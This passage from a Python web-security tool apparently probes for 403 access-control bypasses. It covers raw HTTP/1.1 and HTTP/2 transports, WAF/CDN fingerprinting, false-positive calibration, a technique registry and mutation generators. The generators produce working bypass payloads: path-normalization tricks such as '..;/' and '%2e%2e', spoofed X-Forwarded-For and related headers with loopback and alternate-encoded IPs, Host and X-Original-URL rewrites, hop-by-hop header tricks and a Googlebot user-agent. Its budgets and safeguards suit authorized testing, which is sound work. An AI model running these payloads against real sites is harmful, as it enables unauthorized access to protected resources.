            if req.absolute_form:
                request_target = target.scheme + "://" + target.authority + req.raw_target
            else:
                request_target = req.raw_target
            has_host = any(k.lower() == "host" for k, _ in req.headers)
            lines = [req.method + " " + request_target + " " + req.http_version]
            if not has_host:
                lines.append("Host: " + target.authority)
            for k, v in req.headers:
                lines.append(k + ": " + v)
            low = {k.lower() for k, _ in req.headers}
            if "accept-encoding" not in low:
                lines.append("Accept-Encoding: identity")
            if "accept" not in low:
                lines.append("Accept: */*")
            if "connection" not in low:
                lines.append("Connection: close")
            if req.body and "content-length" not in low:
                lines.append("Content-Length: " + str(len(req.body)))
            raw = ("\r\n".join(lines) + "\r\n\r\n").encode("iso-8859-1", "replace")
            if req.body:
                raw += req.body
            sock.sendall(raw)
            data = self._recv_message(sock, head_only=(req.method == "HEAD"))
            elapsed = time.time() - t0
            if not data:
                return HttpResponse(error="empty response", elapsed=elapsed, tls_version=tls_version)
            return _parse_raw_response(data, elapsed, tls_version)
        except socket.timeout as e:
            return HttpResponse(error="timeout: " + str(e), elapsed=time.time() - t0, tls_version=tls_version)
        except (ConnectionResetError, ConnectionError) as e:
            return HttpResponse(error="conn-reset: " + str(e), elapsed=time.time() - t0, tls_version=tls_version)
        except ssl.SSLError as e:
            return HttpResponse(error="tls-error: " + str(e), elapsed=time.time() - t0, tls_version=tls_version)
        except OSError as e:
            return HttpResponse(error="os-error: " + str(e), elapsed=time.time() - t0, tls_version=tls_version)
        except Exception as e:  # pragma: no cover - defensive
            return HttpResponse(error="error: " + str(e), elapsed=time.time() - t0, tls_version=tls_version)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass


class Http2Transport:
    """HTTP/2 differential axis via httpx (only if installed)."""

    available = _HAVE_HTTPX

    def __init__(self, timeout: float = DEFAULT_TIMEOUT, verify_tls: bool = False,
                 proxy: Optional[str] = None):
        self.timeout = timeout
        self.verify_tls = verify_tls
        self.proxy = proxy

    def send(self, target: Target, req: HttpRequest) -> HttpResponse:
        if not _HAVE_HTTPX:
            return HttpResponse(error="http2-unavailable (httpx not installed)")
        t0 = time.time()
        url = target.scheme + "://" + target.authority + req.raw_target
        hdrs = {k: v for k, v in req.headers if k.lower() != "host"}
        try:
            kwargs = dict(http2=True, verify=self.verify_tls, timeout=self.timeout,
                          follow_redirects=False)
            if self.proxy:
                kwargs["proxies"] = "http://" + self.proxy
            with httpx.Client(**kwargs) as client:
                r = client.request(req.method, url, headers=hdrs, content=req.body or None)
                elapsed = time.time() - t0
                headers = [(k, v) for k, v in r.headers.items()]
                body = r.content[:MAX_BODY_BYTES]
                ver = "HTTP/2" if r.http_version == "HTTP/2" else r.http_version
                return HttpResponse(status=r.status_code, reason=r.reason_phrase,
                                    http_version=ver, headers=headers, body=body, elapsed=elapsed)
        except Exception as e:
            return HttpResponse(error="http2-error: " + str(e), elapsed=time.time() - t0)


class Engine:
    """Transport facade with budget, retries, pacing and circuit breaker."""

    def __init__(self, timeout: float = DEFAULT_TIMEOUT, retries: int = DEFAULT_RETRIES,
                 verify_tls: bool = False, proxy: Optional[str] = None,
                 rate: float = 0.0, budget: Optional[Budget] = None,
                 extra_headers: Optional[List[Tuple[str, str]]] = None):
        self.raw = RawTransport(timeout=timeout, verify_tls=verify_tls, proxy=proxy)
        self.h2 = Http2Transport(timeout=timeout, verify_tls=verify_tls, proxy=proxy)
        self.retries = retries
        self.rate = rate
        self.budget = budget or Budget(DEFAULT_GLOBAL_BUDGET, DEFAULT_PER_TARGET_BUDGET)
        self.breakers: Dict[str, CircuitBreaker] = {}
        self.extra_headers = extra_headers or []
        self._last_request: Dict[str, float] = {}
        self._lock = threading.Lock()
        self.sent = 0

    def breaker_for(self, key: str) -> CircuitBreaker:
        with self._lock:
            b = self.breakers.get(key)
            if b is None:
                b = CircuitBreaker()
                self.breakers[key] = b
            return b

    def _pace(self, key: str, backoff: float) -> None:
        delay = self.rate + backoff
        if delay <= 0:
            return
        with self._lock:
            last = self._last_request.get(key, 0.0)
            now = time.time()
            wait = (last + delay) - now
        if wait > 0:
            time.sleep(min(wait, 6.0))

    def send(self, target: Target, req: HttpRequest, use_http2: bool = False) -> HttpResponse:
        key = target.authority
        breaker = self.breaker_for(key)
        if breaker.tripped:
            return HttpResponse(error="circuit-open (target rate-limited/overloaded)")
        if not self.budget.can_spend(key):
            return HttpResponse(error="budget-exhausted")
        if self.extra_headers:
            low = {k.lower() for k, _ in req.headers}
            merged = list(req.headers)
            for k, v in self.extra_headers:
                if k.lower() not in low:
                    merged.append((k, v))
            req = HttpRequest(method=req.method, raw_target=req.raw_target, headers=merged,
                              http_version=req.http_version, body=req.body,
                              absolute_form=req.absolute_form)
        transport = self.h2 if use_http2 else self.raw
        resp = HttpResponse(error="not-sent")
        for attempt in range(self.retries + 1):
            self._pace(key, breaker.backoff)
            self.budget.spend(key)
            with self._lock:
                self.sent += 1
                self._last_request[key] = time.time()
            resp = transport.send(target, req)
            breaker.record(resp.status, resp.error)
            if resp.error is None and resp.status != 0:
                break
            if resp.error and ("budget" in resp.error or "unavailable" in resp.error or "circuit" in resp.error):
                break
        return resp

# =============================================================================
# SECTION 7. Technology / WAF / CDN fingerprinting (passive; drives selection)
# =============================================================================
SIG_CONFIRMED = "CONFIRMED_SIGNAL"
SIG_PROBABLE = "PROBABLE"
SIG_POSSIBLE = "POSSIBLE"
SIG_UNKNOWN = "UNKNOWN"


@dataclass
class TechSignal:
    name: str
    category: str            # waf | cdn | server | framework
    confidence: str          # CONFIRMED_SIGNAL | PROBABLE | POSSIBLE
    evidence: str


# header/body signatures -> (name, category)
_HEADER_SIGS = [
    ("cf-ray", "Cloudflare", "cdn"),
    ("cf-cache-status", "Cloudflare", "cdn"),
    ("x-amz-cf-id", "AWS CloudFront", "cdn"),
    ("x-amz-cf-pop", "AWS CloudFront", "cdn"),
    ("x-akamai-transformed", "Akamai", "cdn"),
    ("x-akamai-request-id", "Akamai", "cdn"),
    ("x-fastly-request-id", "Fastly", "cdn"),
    ("fastly-debug-digest", "Fastly", "cdn"),
    ("x-azure-ref", "Azure Front Door", "cdn"),
    ("x-msedge-ref", "Azure Front Door", "cdn"),
    ("x-sucuri-id", "Sucuri", "waf"),
    ("x-sucuri-cache", "Sucuri", "waf"),
    ("x-iinfo", "Imperva Incapsula", "waf"),
    ("x-cdn", "Imperva/Generic CDN", "cdn"),
    ("x-waf-event-info", "Generic WAF", "waf"),
    ("x-amzn-requestid", "AWS (API Gateway/ALB)", "framework"),
    ("x-amzn-trace-id", "AWS ALB/ELB", "framework"),
    ("x-served-by", "Fastly/Varnish", "cdn"),
    ("x-varnish", "Varnish", "cdn"),
    ("x-envoy-upstream-service-time", "Envoy", "server"),
    ("x-powered-by", None, "framework"),
    ("server", None, "server"),
]
_SERVER_VALUE_SIGS = [
    ("cloudflare", "Cloudflare", "cdn"),
    ("nginx", "Nginx", "server"),
    ("apache", "Apache", "server"),
    ("microsoft-iis", "IIS", "server"),
    ("iis", "IIS", "server"),
    ("openresty", "OpenResty (Nginx)", "server"),
    ("envoy", "Envoy", "server"),
    ("awselb", "AWS ELB", "server"),
    ("gunicorn", "Gunicorn (Python)", "framework"),
    ("express", "Node/Express", "framework"),
    ("kestrel", "ASP.NET Kestrel", "framework"),
    ("tomcat", "Apache Tomcat", "framework"),
    ("jetty", "Jetty", "framework"),
    ("akamaighost", "Akamai", "cdn"),
]
_BODY_SIGS = [
    ("cloudflare", "Cloudflare", "cdn", SIG_PROBABLE),
    ("attention required", "Cloudflare", "waf", SIG_PROBABLE),
    ("access denied", "Generic WAF/ACL", "waf", SIG_POSSIBLE),
    ("request blocked", "Generic WAF", "waf", SIG_PROBABLE),
    ("incapsula", "Imperva Incapsula", "waf", SIG_CONFIRMED),
    ("mod_security", "ModSecurity", "waf", SIG_CONFIRMED),
    ("modsecurity", "ModSecurity", "waf", SIG_CONFIRMED),
    ("the requested url was rejected", "F5 BIG-IP ASM", "waf", SIG_PROBABLE),
    ("akamai", "Akamai", "cdn", SIG_POSSIBLE),
]


def fingerprint_technology(resps: List[HttpResponse]) -> List[TechSignal]:
    signals: Dict[str, TechSignal] = {}

    def add(name: str, category: str, conf: str, ev: str) -> None:
        if not name:
            return
        prev = signals.get(name)
        order = {SIG_POSSIBLE: 1, SIG_PROBABLE: 2, SIG_CONFIRMED: 3}
        if prev is None or order.get(conf, 0) > order.get(prev.confidence, 0):
            signals[name] = TechSignal(name, category, conf, ev)

    for resp in resps:
        if resp is None:
            continue
        for hk, name, cat in _HEADER_SIGS:
            val = resp.header(hk)
            if val is None:
                continue
            if name is None:
                # generic server / x-powered-by value parsing
                low = val.lower()
                matched = False
                for needle, sname, scat in _SERVER_VALUE_SIGS:
                    if needle in low:
                        add(sname, scat, SIG_CONFIRMED, hk + ": " + val[:60])
                        matched = True
                if not matched and val.strip():
                    add(val.split("/")[0].strip()[:40] or "server", cat, SIG_POSSIBLE, hk + ": " + val[:60])
            else:
                add(name, cat, SIG_CONFIRMED, "header " + hk)
        # body signatures
        body_low = ""
        try:
            body_low = (resp.body or b"")[:16384].decode("utf-8", "replace").lower()
        except Exception:
            pass
        for needle, name, cat, conf in _BODY_SIGS:
            if needle in body_low:
                add(name, cat, conf, "body marker '" + needle + "'")
        # set-cookie heuristics
        for ck in resp.all_headers("set-cookie"):
            cl = ck.lower()
            if "__cfduid" in cl or "cf_clearance" in cl or "__cf_bm" in cl:
                add("Cloudflare", "cdn", SIG_CONFIRMED, "cf cookie")
            if "incap_ses" in cl or "visid_incap" in cl:
                add("Imperva Incapsula", "waf", SIG_CONFIRMED, "incapsula cookie")
            if "aws-waf-token" in cl or "awsalb" in cl:
                add("AWS (ALB/WAF)", "waf", SIG_PROBABLE, "aws cookie")
            if "asp.net" in cl or "aspsessionid" in cl:
                add("ASP.NET/IIS", "framework", SIG_PROBABLE, "asp.net cookie")
            if "jsessionid" in cl:
                add("Java servlet (Tomcat/Jetty)", "framework", SIG_PROBABLE, "jsessionid cookie")
            if "phpsessid" in cl:
                add("PHP", "framework", SIG_PROBABLE, "phpsessid cookie")
            if "laravel_session" in cl:
                add("Laravel (PHP)", "framework", SIG_CONFIRMED, "laravel cookie")
            if "express" in cl or "connect.sid" in cl:
                add("Node/Express", "framework", SIG_PROBABLE, "express cookie")
    return list(signals.values())


def tech_names(signals: List[TechSignal], category: Optional[str] = None) -> List[str]:
    return [s.name for s in signals if category is None or s.category == category]


def has_tech(signals: List[TechSignal], needle: str) -> bool:
    return any(needle.lower() in s.name.lower() for s in signals)


# =============================================================================
# SECTION 8. Response comparator (multi-signal) + false-positive defence
# =============================================================================
def _jaccard(a: str, b: str) -> float:
    sa = set(a.split())
    sb = set(b.split())
    if not sa and not sb:
        return 1.0
    if not sa or not sb:
        return 0.0
    inter = len(sa & sb)
    union = len(sa | sb)
    return inter / union if union else 0.0


def body_similarity(a: bytes, b: bytes) -> float:
    """Cheap token-set similarity on decoded text, length-aware."""
    try:
        ta = a[:16384].decode("utf-8", "replace")
        tb = b[:16384].decode("utf-8", "replace")
    except Exception:
        return 0.0
    jac = _jaccard(ta, tb)
    # length ratio dampener
    la, lb = len(a) or 1, len(b) or 1
    lr = min(la, lb) / max(la, lb)
    return round((jac * 0.7) + (lr * 0.3), 4)


# Volatile-token patterns that make two renders of the SAME page look different
# (request ids, cache ids, timestamps, csrf/nonce tokens, uuids, long hex/epoch).
_VOLATILE_PATTERNS = [
    re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", re.I),  # uuid
    re.compile(r"\b[0-9a-f]{16,}\b", re.I),                                              # long hex id
    re.compile(r"\b\d{10,13}\b"),                                                        # epoch ms/s
    re.compile(r"\d{4}-\d{2}-\d{2}[t ]\d{2}:\d{2}:\d{2}", re.I),                        # iso datetime
    re.compile(r"(?i)(request[_-]?id|trace[_-]?id|x-amz-cf-id|ray|nonce|csrf|cache[_-]?id|etag)"
               r"[\"'=:\s]+[A-Za-z0-9_\-/=+.]+"),
]


def normalize_body(b: bytes, cap: int = 16384) -> str:
    """Return a canonical form of a body with volatile tokens masked and whitespace
    collapsed, so dynamic timestamps / request-ids do not look like distinct content."""
    try:
        t = b[:cap].decode("utf-8", "replace")
    except Exception:
        return ""
    for pat in _VOLATILE_PATTERNS:
        t = pat.sub("<v>", t)
    t = re.sub(r"\s+", " ", t).strip().lower()
    return t


def normalized_sha(b: bytes) -> str:
    return hashlib.sha256(normalize_body(b).encode("utf-8", "replace")).hexdigest()


def normalized_equal(a: bytes, b: bytes) -> bool:
    """True when two bodies are the SAME page apart from volatile tokens."""
    if not a or not b:
        return a == b
    return normalize_body(a) == normalize_body(b)


def baseline_body_stable(b1: bytes, b2: bytes) -> bool:
    """Whether two 403 baseline bodies are reproducible enough to calibrate against.

    A pair that matches after volatile-token normalization, or is broadly similar,
    is stable. A pair that fails both is a highly dynamic 403 page whose body cannot
    serve as a reliable reference for later TARGET_LIKE comparisons -> treat the
    baseline as unstable rather than risk a false bypass."""
    if not b1 or not b2:
        return True  # nothing to compare; the status gate already decided
    if normalized_equal(b1, b2):
        return True
    return body_similarity(b1, b2) >= 0.85


@dataclass
class Delta:
    status_delta: bool
    length_delta: int
    hash_same: bool
    similarity: float
    content_type_delta: bool
    redirect_delta: bool
    title_same: bool


def compute_delta(baseline: Fingerprint, fp: Fingerprint,
                  baseline_body: bytes, resp_body: bytes) -> Delta:
    return Delta(
        status_delta=(baseline.status != fp.status),
        length_delta=(fp.body_length - baseline.body_length),
        hash_same=(baseline.body_sha256 == fp.body_sha256),
        similarity=body_similarity(baseline_body, resp_body),
        content_type_delta=(baseline.content_type != fp.content_type),
        redirect_delta=(baseline.location != fp.location),
        title_same=(baseline.title == fp.title),
    )


class Calibration:
    """Baseline + calibration fingerprints used to reject false positives."""

    def __init__(self) -> None:
        self.baseline_fp: Optional[Fingerprint] = None
        self.baseline_body: bytes = b""
        self.homepage_fp: Optional[Fingerprint] = None
        self.homepage_body: bytes = b""
        self.random_fp: Optional[Fingerprint] = None   # impossible sibling
        self.random_body: bytes = b""
        self.parent_fp: Optional[Fingerprint] = None
        self.parent_body: bytes = b""
        self.spa_fallback: bool = False
        self.custom_404: bool = False
        self.wildcard_200: bool = False

    def analyse(self) -> None:
        # SPA fallback / wildcard: impossible sibling returns 200
        if self.random_fp and self.random_fp.status in (200, 204, 206):
            self.wildcard_200 = True
            # if its body is HTML-ish and similar to homepage -> SPA shell
            if self.homepage_body and body_similarity(self.random_body, self.homepage_body) > 0.75:
                self.spa_fallback = True
        if self.random_fp and self.random_fp.status in (404, 410):
            self.custom_404 = True

    def classify_semantics(self, resp: HttpResponse, fp: Fingerprint) -> Tuple[str, str]:
        """Return (semantic_label, rationale). A single source of truth for what a
        response *is*, independent of its status code. Used by both the FP defence
        and the evidence model."""
        body = resp.body or b""
        st = fp.status
        # transport / infra states first
        if resp.error:
            return SEM_ERROR, "transport error: " + str(resp.error)
        if st == 429:
            return SEM_RATE_LIMIT, "429 rate-limited"
        if st in (502, 503, 504):
            return SEM_CDN_ERROR, "%d upstream/edge error" % st
        if fp.challenge_markers:
            return SEM_CHALLENGE, "challenge/bot markers: " + ",".join(fp.challenge_markers[:3])
        # redirects
        if st in (301, 302, 303, 307, 308):
            loc = (resp.header("location") or "").lower()
            if any(m in loc for m in LOGIN_MARKERS):
                return SEM_LOGIN, "redirect to auth endpoint: " + (resp.header("location") or "")[:80]
            return SEM_REDIRECT, "redirect -> " + (resp.header("location") or "")[:80]
        # body-marker based
        text_low = ""
        try:
            text_low = body[:8192].decode("utf-8", "replace").lower()
        except Exception:
            pass
        if any(m in text_low for m in MAINTENANCE_MARKERS):
            return SEM_MAINTENANCE, "maintenance markers present"
        if st in (200, 201, 206):
            if fp.body_length == 0:
                return SEM_EMPTY, "empty 2xx body"
            # equal/similar to known calibration surfaces (normalized comparison
            # defeats dynamic timestamps / request-ids that only look distinct)
            if self.homepage_fp and (fp.body_sha256 == self.homepage_fp.body_sha256):
                return SEM_HOMEPAGE, "body identical to site homepage"
            if self.homepage_body and normalized_equal(body, self.homepage_body):
                return SEM_HOMEPAGE, "body ==homepage after volatile-token normalization"
            if self.homepage_body and body_similarity(body, self.homepage_body) > 0.9:
                return SEM_HOMEPAGE, "body ~homepage (sim>0.9)"
            if self.random_fp and (fp.body_sha256 == self.random_fp.body_sha256):
                lbl = SEM_SPA if self.spa_fallback else SEM_SOFT404
                return lbl, "body identical to impossible-sibling"
            if self.random_body and normalized_equal(body, self.random_body):
                lbl = SEM_SPA if self.spa_fallback else SEM_SOFT404
                return lbl, "body ==impossible-sibling after normalization"
            if self.random_body and body_similarity(body, self.random_body) > 0.9:
                lbl = SEM_SPA if self.spa_fallback else SEM_SOFT404
                return lbl, "body ~impossible-sibling"
            # Aligned with the homepage/impossible-sibling cutoff (0.9): a 2xx that is
            # 0.90-0.95 similar to the original 403 deny page is a soft block, not a
            # distinct protected resource, so it must NOT fall through to TARGET_LIKE.
            if self.baseline_body and body_similarity(body, self.baseline_body) > 0.9:
                return SEM_DENY, "body ~original 403 deny page (soft block)"
            if any(m in text_low for m in LOGIN_BODY_MARKERS):
                return SEM_LOGIN, "login form markers in 2xx body"
            return SEM_TARGET_LIKE, "distinct content, unlike any calibration surface"
        if st == 204:
            return SEM_EMPTY, "204 no content"
        if st in (404, 410):
            return SEM_SOFT404, "%d not-found" % st
        if st == 401:
            return SEM_LOGIN, "401 authentication required"
        if st in (400, 431, 421):
            return SEM_GENERIC_ERROR, "%d parser/protocol error" % st
        if st == 403:
            return SEM_DENY, "403 forbidden (deny page)"
        if st >= 500:
            return SEM_GENERIC_ERROR, "%d server error" % st
        return SEM_UNKNOWN, "unclassified (%d)" % st

    def is_false_positive(self, resp: HttpResponse, fp: Fingerprint,
                          checks: List[str]) -> bool:
        label, why = self.classify_semantics(resp, fp)
        if label in FP_LABELS:
            checks.append(label + ": " + why)
            return True
        return False

# =============================================================================
# SECTION 9. Technique registry (the brain's knowledge base)
# =============================================================================
RISK_SAFE = "safe"
RISK_DIAG = "parser-diagnostic"
RISK_STATE = "potentially-state-changing"


@dataclass
class Technique:
    technique_id: str
    family: str
    name: str
    description: str
    confidence_prior: float          # 0..1 base reliability of the technique itself
    request_cost: int                # approx number of mutations
    risk_level: str
    expected_signals: List[str]
    false_positive_patterns: List[str]
    confirmation_requirements: str
    research_key: str
    implementation_status: str = "implemented"
    validation_status: str = "lab-validated"
    requires_unsafe: bool = False
    requires_http2: bool = False

    def research_sources(self) -> List[str]:
        return [s.summary() for s in RESEARCH_REGISTRY.get(self.research_key, [])]


TECHNIQUES: List[Technique] = [
    Technique("T-PATH", "path", "Path normalization / representation",
              "Alternate path representations (slash/dot/semicolon/encoding/case/suffix) that an "
              "edge filter and a downstream router may normalise differently.",
              0.7, 40, RISK_DIAG,
              ["403->2xx with distinct content", "403->404 (routing)", "403->400 (parser)"],
              ["200 homepage", "SPA fallback", "soft-404"],
              "distinct 2xx + replay + minimal-condition", "path"),
    Technique("T-ENC", "encoding", "Multi-encoding differential",
              "Single/double/mixed percent-encoding of path characters probing frontend-accepts + "
              "backend-decodes disagreement (both halves required).",
              0.6, 18, RISK_DIAG,
              ["403->2xx distinct", "403->404", "403->400"],
              ["parser error only", "edge-accepts without backend change"],
              "distinct 2xx + replay; prove backend decoded", "encoding"),
    Technique("T-METHOD", "method", "HTTP method differential",
              "Method-based access-control gaps. Safe methods by default; state-changing methods "
              "and method-override headers are opt-in and reported as behaviour evidence only.",
              0.55, 12, RISK_SAFE,
              ["403->2xx on alternate method", "Allow exposes methods"],
              ["403->405 (not bypass)", "403->400 (not bypass)"],
              "distinct 2xx + replay; distinguish method change from ACL bypass", "method"),
    Technique("T-IP", "ip", "Client-IP trust headers",
              "Access control that trusts client-supplied IP headers (XFF, X-Real-IP, Forwarded ...).",
              0.5, 22, RISK_SAFE,
              ["403->2xx when trusted IP asserted"],
              ["no change", "CORS noise"],
              "single-variable + replay + ablation", "ip"),
    Technique("T-HOST", "host", "Host / authority discrepancy",
              "Routing/access decisions bound to Host/authority; alternate and duplicate Host values.",
              0.4, 12, RISK_DIAG,
              ["403->2xx on alternate Host", "400/421/431 = parser"],
              ["421 misdirected", "400 bad host"],
              "distinct 2xx + replay; 400/421/431 are parser evidence", "host"),
    Technique("T-UA", "ua", "User-Agent / client classification",
              "Access control incorrectly dependent on client classification (browser vs bot).",
              0.35, 8, RISK_SAFE,
              ["403->2xx for a specific client profile"],
              ["no change"],
              "single-variable + replay", "ua"),
    Technique("T-ORIGIN", "origin", "Origin trust",
              "Origin-header based trust (distinct from CORS response headers).",
              0.35, 8, RISK_SAFE,
              ["403->2xx when trusted Origin asserted"],
              ["ACAO present but status unchanged (CORS != bypass)"],
              "status/body change (not just CORS header) + replay", "origin"),
    Technique("T-REFERER", "referer", "Referer trust",
              "Referer-based access control (edge filters can 403 on Referer).",
              0.35, 8, RISK_SAFE,
              ["403->2xx when self/blocked-path Referer asserted"],
              ["no change"],
              "single-variable + replay", "referer"),
    Technique("T-REWRITE", "rewrite", "X-Original-URL / X-Rewrite-URL routing",
              "Backend honours a URL-rewrite header while the frontend filters only the visible URL. "
              "Uses a two-step diagnostic (impossible target first).",
              0.6, 8, RISK_DIAG,
              ["impossible header target changes response (backend honours header)",
               "blocked header target -> distinct 2xx"],
              ["header ignored", "same blocked path echoed with no routing change"],
              "two-step proof + distinct 2xx + replay", "rewrite"),
    Technique("T-FWD", "forwarded", "Forwarded / proto / port / host",
              "Trust-boundary signals (Forwarded, X-Forwarded-Proto/Port/Host).",
              0.35, 10, RISK_SAFE,
              ["403->2xx when forwarding signal asserted"],
              ["no change"],
              "single-variable + replay", "forwarded"),
    Technique("T-VER", "version", "HTTP version differential",
              "Frontend/backend behave differently across HTTP/1.0, HTTP/1.1 and HTTP/2.",
              0.3, 3, RISK_DIAG,
              ["403->2xx on a different HTTP version"],
              ["no change", "version downgrade rejected"],
              "distinct 2xx + replay on that version", "version"),
    Technique("T-ABSFORM", "path", "Absolute-form request target",
              "Absolute-form request target (proxy routing/parser diagnostic).",
              0.25, 2, RISK_DIAG,
              ["routing/parse change"],
              ["400 parser rejection"],
              "distinct 2xx + replay", "path"),
    Technique("T-HOP", "hopbyhop", "Hop-by-hop / duplicate trust-header diagnostic",
              "Assert a trust header via a hop-by-hop Connection token, or send conflicting "
              "duplicate trust headers, to reveal frontend/backend disagreement. Read-only, "
              "header-only; a 400/parser response is parser evidence, not a bypass.",
              0.3, 2, RISK_DIAG,
              ["403->2xx when a stripped/duplicated trust header is honoured downstream"],
              ["no change", "400 parser rejection"],
              "distinct 2xx + replay + ablation", "hopbyhop"),
    Technique("T-SMUGGLE", "smuggling", "Frontend/backend parser differential (research)",
              "Research-relevance detection for request-target ambiguity / normalization disagreement. "
              "NOT auto-exploited; flagged for MANUAL INVESTIGATION.",
              0.4, 0, RISK_DIAG,
              ["divergent parsing evidence across axes"],
              ["none"],
              "manual investigation recommended", "smuggling",
              implementation_status="research-detection", validation_status="experimental"),
]

TECHNIQUE_BY_ID = {t.technique_id: t for t in TECHNIQUES}


# =============================================================================
# SECTION 10. Mutation engine (structured generators per family)
# =============================================================================
@dataclass
class Mutation:
    technique_id: str
    family: str
    label: str                       # human description of the concrete mutation
    request: HttpRequest
    variable: str                    # ablation variable tag
    note: str = ""
    use_http2: bool = False
    special: str = ""                # e.g. "rewrite-probe" / "rewrite-attack"

    def dedup_key(self) -> str:
        hdrs = tuple(sorted((k.lower(), v) for k, v in self.request.headers))
        return "|".join([self.request.method, self.request.raw_target,
                         self.request.http_version, str(self.request.absolute_form),
                         repr(hdrs)])


BROWSER_PROFILES = {
    "chrome": [
        ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"),
        ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,"
                  "image/webp,*/*;q=0.8"),
        ("Accept-Language", "en-US,en;q=0.9"),
        ("Sec-Fetch-Site", "none"),
        ("Sec-Fetch-Mode", "navigate"),
        ("Sec-Fetch-Dest", "document"),
        ("Sec-CH-UA", '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"'),
        ("Upgrade-Insecure-Requests", "1"),
    ],
    "firefox": [
        ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) "
                       "Gecko/20100101 Firefox/125.0"),
        ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
        ("Accept-Language", "en-US,en;q=0.5"),
    ],
    "safari": [
        ("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                       "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15"),
    ],
    "edge": [
        ("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0"),
    ],
    "mobile": [
        ("User-Agent", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) "
                       "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1"),
    ],
    "googlebot": [
        ("User-Agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    ],
}

IP_HEADERS = [
    "X-Forwarded-For", "X-Real-IP", "X-Client-IP", "Client-IP", "True-Client-IP",
    "X-Originating-IP", "X-Remote-IP", "X-Remote-Addr", "X-ProxyUser-Ip",
    "X-Custom-IP-Authorization", "Forwarded",
]
IP_VALUES = ["127.0.0.1", "localhost", "10.0.0.1", "172.16.0.1", "192.168.0.1", "::1", "0.0.0.0"]

# hop-by-hop headers: a proxy may strip these, so asserting trust via them is a
# frontend/backend differential diagnostic (RFC 9110 sec 7.6.1).
HOP_BY_HOP_HEADERS = ["Connection", "Keep-Alive", "Proxy-Authenticate", "TE",
                      "Trailer", "Transfer-Encoding", "Upgrade"]


def ipv4_alt_forms(ip: str) -> List[Tuple[str, str]]:
    """Alternative textual representations of an IPv4 literal that some parsers accept
    (decimal, octal, hex, dotted-hex, short forms). Returns (label, value)."""
    try:
        packed = ipaddress.IPv4Address(ip)
    except Exception:
        return []
    n = int(packed)
    a, b, c, d = [(n >> s) & 0xFF for s in (24, 16, 8, 0)]
    out = [
        ("decimal", str(n)),
        ("octal-dotted", "%04o.%04o.%04o.%04o" % (a, b, c, d)),
        ("hex", "0x%08x" % n),
        ("hex-dotted", "0x%02x.0x%02x.0x%02x.0x%02x" % (a, b, c, d)),
    ]
    if a == 127 and b == 0 and c == 0:
        out.append(("short-127.1", "127.1"))
    return out


def ipv6_forms(ip: str) -> List[Tuple[str, str]]:
    """Common IPv6 textual forms for a loopback/mapped address."""
    forms = [("compressed", "::1"),
             ("expanded", "0000:0000:0000:0000:0000:0000:0000:0001"),
             ("v4-mapped", "::ffff:127.0.0.1"),
             ("bracketed", "[::1]")]
    return forms


def fullwidth_encode(segment: str) -> str:
    """Percent-encoded UTF-8 of the fullwidth Unicode equivalent of an ASCII segment.
    NFKC-normalizes back to the ASCII form -> a legitimate Unicode parser-ambiguity test."""
    out = []
    for ch in segment:
        o = ord(ch)
        if 0x41 <= o <= 0x5A or 0x61 <= o <= 0x7A:
            out.append(chr(o + 0xFEE0))
        else:
            out.append(ch)
    return pct_encode_all("".join(out))


def _req(target: Target, raw_target: str, method: str = "GET",
         headers: Optional[List[Tuple[str, str]]] = None, version: str = "HTTP/1.1",
         body: bytes = b"", absolute_form: bool = False) -> HttpRequest:
    return HttpRequest(method=method, raw_target=raw_target, headers=headers or [],
                       http_version=version, body=body, absolute_form=absolute_form)

def _with_query(path: str, query: str) -> str:
    return path + (("?" + query) if query else "")


def gen_path(target: Target) -> List[Mutation]:
    P = target.path
    q = target.query
    muts: List[Mutation] = []
    segs = [s for s in P.split("/") if s != ""]
    S = segs[-1] if segs else ""
    prefix = P[:len(P) - len(S)] if S and P.endswith(S) else (P.rstrip("/") + "/")
    if not prefix.endswith("/"):
        prefix = prefix + "/"

    def add(label: str, newpath: str, note: str = "") -> None:
        muts.append(Mutation("T-PATH", "path", label,
                             _req(target, _with_query(newpath, q)), "path", note))

    # trailing / slash normalization
    if P.endswith("/"):
        add("strip trailing slash", P.rstrip("/") or "/")
    else:
        add("append trailing slash", P + "/")
    add("leading double slash", "/" + P)
    add("internal double slash before last segment", prefix + "/" + S if S else P + "/")
    add("trailing double slash", P + "//")
    add("/./ prefix", "/." + P)
    add("trailing /.", P + "/.")
    add("trailing /..", P + "/..")
    if S:
        add("dot-segment rejoin (x/../seg)", prefix + rand_token(4) + "/../" + S,
            "normalizes back to original path")
        add("encoded-dot rejoin (%2e%2e)", prefix + rand_token(4) + "/%2e%2e/" + S)
        add("segment dot suffix", prefix + S + ".")
        add("segment double-dot suffix", prefix + S + "..")
        # semicolon / path parameters
        add("semicolon param on segment", prefix + S + ";" + rand_token(3))
        add("semicolon slash", P + ";/")
        add("..;/ traversal param", prefix + "..;/" + S)
        add("segment;/ ", prefix + S + ";/")
        # encoded slash
        add("encoded slash before last segment", prefix.rstrip("/") + "%2f" + S)
        add("trailing encoded slash", P + "%2f")
        # encoded first/second char of last segment
        add("percent-encode first char of segment", prefix + pct_encode_first(S))
        if len(S) > 1:
            add("percent-encode 2nd char of segment", prefix + pct_encode_nth(S, 1))
        # case variants
        if S.lower() != S.upper():
            add("UPPERCASE last segment", prefix + S.upper())
            add("Capitalized last segment", prefix + (S[:1].upper() + S[1:]))
            add("sWaPcAsE last segment", prefix + S.swapcase())
        # extensions / suffixes
